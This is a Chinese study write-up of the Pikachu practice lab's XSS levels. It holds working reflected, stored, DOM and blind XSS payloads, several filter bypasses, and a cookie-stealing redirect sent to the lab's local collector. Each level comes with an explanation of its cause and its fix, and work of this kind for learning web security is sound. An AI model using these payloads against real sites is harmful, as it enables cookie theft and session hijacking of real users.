---
date: 2026-12-03
categories:
  - 练习
  - 信息安全
---
# Pikachu练习平台- Cross-Site Scripting（简称 **XSS**，跨站脚本攻击）
## 1. Cross-Site Scripting概述
Cross-Site Scripting 简称为“CSS”，为避免与前端叠成样式表的缩写"CSS"冲突，故又称XSS。一般XSS可以分为如下几种常见类型：
-    1.反射性XSS;
-    2.存储型XSS;
-    3.DOM型XSS;

XSS漏洞一直被评估为web漏洞中危害较大的漏洞，在OWASP TOP10的排名中一直属于前三的江湖地位。
XSS是一种发生在前端浏览器端的漏洞，所以其危害的对象也是前端用户。
形成XSS漏洞的主要原因是程序对输入和输出没有做合适的处理，导致“精心构造”的字符输出在前端时被浏览器当作有效代码解析执行从而产生危害。
因此在XSS漏洞的防范上，一般会采用“对输入进行过滤”和“输出进行转义”的方式进行处理:
- 输入过滤：对输入进行过滤，不允许可能导致XSS攻击的字符输入;
- 输出转义：根据输出点的位置对输出到前端的内容进行适当转义;




## 2. 反射性xss（get）
>所用环境Firefox浏览器
### 操作步骤
1. 用Firefox打开pikachu，在对应环境输入答案

2. 打开`F12` 打开开发者工具，点击左上角拾取按钮选中输入框
3. 在查看器里 HTML 搜索找到 `maxlength="20"`，删掉或者改成 `200`，解除前端长度限制
![](../../assets/img_13.png){ .glightbox }
4. 输入 payload：

```
<script>alert(1)</script>
```
![](../../assets/img_12.png){ .glightbox }

5. 点 `submit`，弹出弹窗即成功。
![](../../assets/img_14.png){ .glightbox }

6. 路线 1：验证 payload 写进了页面源码（截图留证）
- 1. 下方保持【查看器】，看顶部的搜索框（写着「搜索 HTML」
- 2. 在里面输入：`alert`
- 3. 如果搜到 `<script>alert(1)</script>`，说明代码直接反射输出在页面里，没有转义；
   - 找不到就刷新页面，重新提交一次 payload 再搜。
![](../../assets/img_15.png){ .glightbox }
7. 路线 2：测试读取 Cookie（实验拓展）

- 1. 新开标签页，访问 pikachu 首页，登录：账号 `admin`，密码 `123456`
- 2. 回到这个反射 XSS 页面，两种方式任选其一：
   - 方式 A（输入框）：输入 `<script>alert(document.cookie)</script>`，点 submit
   - 方式 B（地址栏）：直接用这条
   ```
   http://127.0.0.1:8080/pikachu/vul/xss/xss_reflected_get.php?message=<script>alert(document.cookie)</script>&submit=submit
   ```

- 3. 弹出框里面出现一串内容，就是当前会话 cookie。
![](../../assets/img_16.png){ .glightbox }
8. 路线 3：查看 Cookie 在开发者工具里

F12 →【存储】→ 左侧 `Cookie` → `127.0.0.1:8080`；登录成功后这里才有值。

9. 路线 4：重新复现一遍弹窗（刚才已经成功过）

如果你想再做一次：

- 输入框方式：确认 `maxlength` 已经改成 200，填入 `<script>alert(1)</script>`，submit
- 地址栏方式：直接粘贴带 payload 的 URL 访问 
>补充说明

- 浏览器里改的 `maxlength` 是临时的，刷新页面就变回 20，属于正常现象；反射型 XSS 的特点是参数跟着 URL 走，一次性反射，不会存入服务器数据库。

### 原理

反射型 XSS：用户可控的输入（这里是 GET 的 message 参数），服务器拿到之后**不做 HTML 转义、过滤**，直接拼到返回的网页源码里。浏览器收到页面，把你传进去的 `<script>` 当成正常 JS 代码解析执行。
特点： payload 放在 URL 里，用户点这个链接才会触发，不会存到服务器数据库，一次性 “反射” 执行。

### 日常危害

1. **窃取 Cookie**：就像你刚才 `alert(document.cookie)`，拿到后攻击者可以冒充这个用户登录账号，不用密码。
2. **页面篡改、钓鱼**：插入代码修改页面内容，伪装成登录框骗账号密码。
3. **诱导跳转**：偷偷跳转到恶意网站，下载木马。
4. **劫持会话**：在用户已登录的网站下执行操作，发消息、改个人信息。
5. **窃取页面内敏感信息**：读取页面上展示的手机号、身份证等。

补充区分：反射型一般需要诱骗受害者点击特制链接；存储型 XSS 危害更大，代码存入服务器，任何人访问页面都会触发。




## 反射性xss（post）
1. **登录**
进入这个关卡，先登录：账号 `admin`，密码 `123456`（右上角提示可以确认）。登录成功后，会出现和 get 关卡很像的输入框。
2. **提交 payload**
在输入框填入：

```
<script>alert(1)</script>
```
![](../../assets/img_17.png){ .glightbox }
点 submit 提交。
✅ 成功就弹出弹窗；再试：

```
<script>alert(document.cookie)</script>
```

拿到登录后的 cookie。
![](../../assets/img_18.png){ .glightbox }
> 
> 重点区别：**POST 参数不会出现在地址栏 URL 里，不能直接把 payload 写在链接上访问**，数据放在 HTTP 请求体里面发送给服务器。
3. **验证证据**
F12 打开查看器，搜索 `alert`，确认 payload 直接拼进页面 HTML、没有转义。
![](../../assets/img_19.png){ .glightbox }
![](../../assets/img_20.png){ .glightbox }

### 和 GET 版本关键区别（写报告重点）

- **GET**：参数放在 URL 里，可以直接构造一条链接发给别人触发；
- **POST**：参数放在请求体，不会出现在地址栏，**不能直接用一条 URL 去攻击**，要通过表单提交、抓包或者构造自动提交表单的页面来诱导受害者触发。
- 原理一样：后端接收输入，没有做 HTML 转义，直接输出到页面，浏览器解析执行 JS。

### 报告一句话小结

反射型 XSS（POST）通过表单 POST 方式提交恶意 JS 代码，服务端未对输入进行 HTML 转义过滤，恶意脚本被反射回页面执行，可窃取登录用户 Cookie，实现会话劫持。




## 储存型xss
### 页面

是留言板，页面地址一般：
`http://127.0.0.1:8080/pikachu/vul/xss/xss_stored.php`

### 操作步骤

1. 进入这个“存储型 xss”页面，就是留言板。
2. 在留言框输入 payload：

```
<script>alert(1)</script>
```
![](../../assets/img_21.png){ .glightbox }
点 `submit` 提交。
3. 提交成功会弹窗；**刷新页面，还会再弹窗**，这是和反射型最大区别——代码存进数据库了。
4. 再试：

```
<script>alert(document.cookie)</script>
```
![](../../assets/img_22.png){ .glightbox }
可以拿到访问者的 Cookie。
5. 证据截图：弹窗、刷新后再次弹窗、F12 源码里看到 payload 直接嵌入、留言列表里这条记录，与上同理。
6. 拓展：换一个浏览器打开这个页面，一样触发，代表别的用户访问也中招。

### 原理

输入的 JS 代码保存到网站数据库，之后任何人访问这条留言页面，服务器取出内容直接输出到网页，没有 HTML 转义，浏览器自动执行脚本，又叫持久型 XSS，危害比反射型更大。

### 和反射型对比

- 反射型：一次性，点特定链接 / 提交一次表单才触发，不存数据库。
- 存储型：永久保存在服务器，只要访问页面就触发，批量影响所有访客。

### 报告小结

存储型 XSS 把恶意脚本存入数据库，页面取出数据直接渲染，未做转义过滤，所有访问该页面的用户都会执行恶意 JS，可窃取 Cookie、钓鱼、篡改页面。




## DOM型xss

### 操作步骤

1. 进入页面，页面有输入框 + 按钮，源码逻辑：拿到输入内容，拼进 `<a href='str'>what do you see?</a>`，用 `innerHTML` 渲染。
   - 直接写 `<script>alert(1)</script>` 一般不会直接成功，因为它被放到 href 引号里面。
2. 输入 payload（推荐）：
```
#' onclick='alert(1)'
```
![](../../assets/img_23.png){ .glightbox }
点按钮，页面出现 `what do you see?`，**点击这个文字链接，弹窗出现**。
另一种：`'><img src="#" onmouseover="alert(1)">`，鼠标移上去触发。
![](../../assets/img_24.png){ .glightbox }
3. 证据：F12 看源码，你的输入被拼进 a 标签；重点：**这个漏洞主要是浏览器前端 JS 拼接造成，不一定经过服务器后端处理**。
![](../../assets/img_25.png){ .glightbox }
4. 还有一个 DOM 变种题（DOM-X）：直接从 URL 参数 `text=` 取值，不需要输入框，直接构造带 payload 的链接。

### 原理

DOM：文档对象模型。DOM 型 XSS 是页面 JS 直接读取用户可控数据（输入框、URL 参数），不安全地拼入 DOM 树，在浏览器本地执行；**很多情况服务器返回的原始页面本身没有恶意代码，是浏览器运行 JS 之后才产生恶意节点**。

### 和前面三种对比

- 反射型 GET：参数在 URL，服务端反射输出
- 反射型 POST：参数在请求体，服务端反射输出
- 存储型：存入数据库，所有人访问都触发
- DOM 型：漏洞发生在前端 JS 处理阶段，不一定传给后端

### 报告小结

DOM 型 XSS 由前端 JavaScript 对用户可控数据进行不安全的 DOM 拼接导致，恶意代码在浏览器侧执行，不一定会在服务器返回的原始源码中出现，可用于窃取 Cookie、劫持页面。



## DOM型xss-x

### 操作方法

方式一：输入框提交

1. 在页面输入框填入 payload：
```
#' onclick='alert(1)'
```
2. 提交，页面出现文字链接，**点击这个链接，弹窗弹出**。
![](../../assets/img_26.png){ .glightbox }

方式二：直接构造 URL
拼接成：

```
http://127.0.0.1:8080/pikachu/vul/xss/xss_dom_x.php?text=%27%3E%3Cimg%20src%3Dx%20onerror%3Dalert%281%29%3E
```
![](../../assets/img_27.png){ .glightbox }

### 报告小结

DOM 型 XSS-X 的数据来源是 URL 的 GET 参数，前端 JS 读取参数后不安全拼接 DOM，不需要后端存储，构造恶意链接诱导受害者点击即可触发，属于客户端侧漏洞。



## xss之盲打
### 步骤

1. 页面地址：`http://127.0.0.1:8080/pikachu/vul/xss/xssblind/index.php`
后台登录地址：`http://127.0.0.1:8080/pikachu/vul/xss/xssblind/admin_login.php`
账号：`admin`，密码：`123456`
2. 在留言框填入 payload（两种任选其一）大名一栏随便填，点提交。前台只会提示 “谢谢参与”，不会弹。
   - 简单弹窗验证：
   ```
   <script>alert(1)</script>
   ```
   ![](../../assets/img_28.png){ .glightbox }
   - 或者图片 onerror（部分环境对 script 过滤时备用）：
   ```
   <img src=x onerror=alert(1)>
   ```
3. 新开标签页，访问后台登录地址，用 `admin / 123456` 登录。
登录成功加载留言列表，就会触发 XSS 弹窗。
4. 进阶（拿 cookie，配合 pikachu 自带 xss 收集平台）

```

<script>document.location='http://127.0.0.1:8080/pikachu/pkxss/xcookie/cookie.php?cookie='+document.cookie</script>
http://127.0.0.1:8080/pikachu/vul/xss/xss_dom_x.php?text=%27%3E%3Cimg%20src%3Dx%20onerror%3Dalert%281%29%3E#
```
![](../../assets/img_29.png){ .glightbox }
管理员后台加载这条留言时，cookie 会提交到 pkxss 平台查看。

### 原理

盲打不是独立漏洞类型，属于存储型 XSS 的一种场景：输出点不在攻击者可见的前台，而在管理员后台，攻击者无法当场确认是否成功，只能等待管理员访问页面触发。

### 报告小结

XSS 盲打是将恶意 JS 提交存入服务端，前端页面无回显，当管理员访问后台查看留言数据时，恶意脚本在管理员浏览器中执行，可窃取管理员 Cookie。


## xss之过滤
Pikachu「XSS 之过滤」，是反射型 GET，源码用正则过滤 `<script`，只简单匹配，没有大小写、其他标签拦截。

页面地址：`http://127.0.0.1:8080/pikachu/vul/xss/xss_01.php`

### 步骤

1. 先测试原生 payload：

```
<script>alert(1)</script>
```

提交后发现 script 被清掉，无法弹窗。
2. 方案 1：大小写混合绕过（最标准）
输入框提交：

```
<ScRipt>alert(1)</ScRipT>
```

提交直接弹窗。
3. 方案 2：换别的标签，不走 script

```
<img src=x onerror=alert(1)>
```

或者

```
<body onload=alert(1)>
```
4. 方案 3：a 标签 onclick（需要点击文字）

```
<a href="#" onclick="alert(1)">click</a>
```

### 原理小结

这里防御是简单正则过滤 `<script`，没有统一转义 HTML，所以大小写变形、其他事件标签可以绕过。属于输入过滤不严导致的 XSS。




## xss之 htmlspecialchars
### 原理

`htmlspecialchars()` 默认参数 `ENT_COMPAT`：转义 `< > & "`，**不转义单引号 `'`**；输出落在 a 标签 href 属性，属性用单引号包裹，所以可以用单引号闭合，插入事件。直接写 `<script>`、`<img>` 不行，因为尖括号被实体编码了。
1. 右键页面空白处 → **查看网页源代码**（不是 F12 元素）。
2. 在源码里找 `href="..."` 那一行，对比你输入的 `'"<>111`：
   - `"` → 变成 `&quot;`
   - `<` → `&lt;`
   - `>` → `&gt;`
   - 如果 `'` 仍然原样是 `'`，没有变成 `&#039;`，就确认：这里是 `htmlspecialchars` 默认 `ENT_COMPAT`，只转双引号，不转单引号。

![](../../assets/img_30.png){ .glightbox }


### 操作步骤

1. 先测试：`'"<>111`，F12 看页面源码，确认单引号保留。
2. 输入 payload（提交之后，点页面上生成的链接文字触发弹窗）

```
' onclick='alert(1)'
```

提交后，页面生成的 a 标签大概变成：

```
<a href='' onclick='alert(1)'>你的输入</a>
```

点击文字就弹窗。

3. 备用写法

```
' onmouseover='alert(1)'
```

鼠标放上去触发，不用点击。

### 补充

如果写代码时加上 `ENT_QUOTES`，单引号也会被转义，这个绕过方式就失效，这道题就是演示这种 “转义不全” 的风险。

### 报告小结

本关卡使用 `htmlspecialchars` 过滤特殊字符，但默认配置不转义单引号；用户输入输出在 a 标签 href 属性中，攻击者利用单引号闭合属性，插入 JS 事件，实现 XSS。




## xss之 href输出
原理：
输入直接放到 `<a href="这里">`，一般会做 `htmlspecialchars` 转义，`< > " '` 被编码，所以不能直接插标签、不能用事件闭合；但 **href 支持 `javascript:` 伪协议**，浏览器点击链接时执行 JS。

Payload：

```
javascript:alert(1)
```

提交之后，点页面上生成的那条链接，就弹窗。

补充：

- 如果浏览器新版本拦截 `javascript:` 协议，就会失败；
- 这一关的核心考点：**href 伪协议 XSS**，不是靠闭合引号。


## xss之 js输出
这一关：**Pikachu XSS 之 js 输出**
要点：你的输入直接放进 JS 字符串里面，不是放在 HTML 标签属性里，源码大致是：

```
$ms='你的输入';
```

字符串是单引号包裹的。

两种常用 payload：

1. 简单闭合（推荐）

```
';alert(1);//
```

效果：`'` 闭合原有字符串，`alert(1)` 执行，`//` 注释掉后面剩下的单引号，不用额外闭合标签。

2. 闭合 script 块

```
'</script><script>alert(1)</script>
```

用 `</script>` 跳出当前脚本块，再新开一个 script 执行代码。

区别：

- 放在 JS 字符串内的 XSS，重点是**闭合 JS 引号**，不是闭合 HTML 属性；
- 如果后端做了 JS 转义（`\'`），上面的 payload 就失效；
- 防御方式：输出到 JS 里时对引号、反斜杠做 JS 转义，而不是只做 HTML 转义。





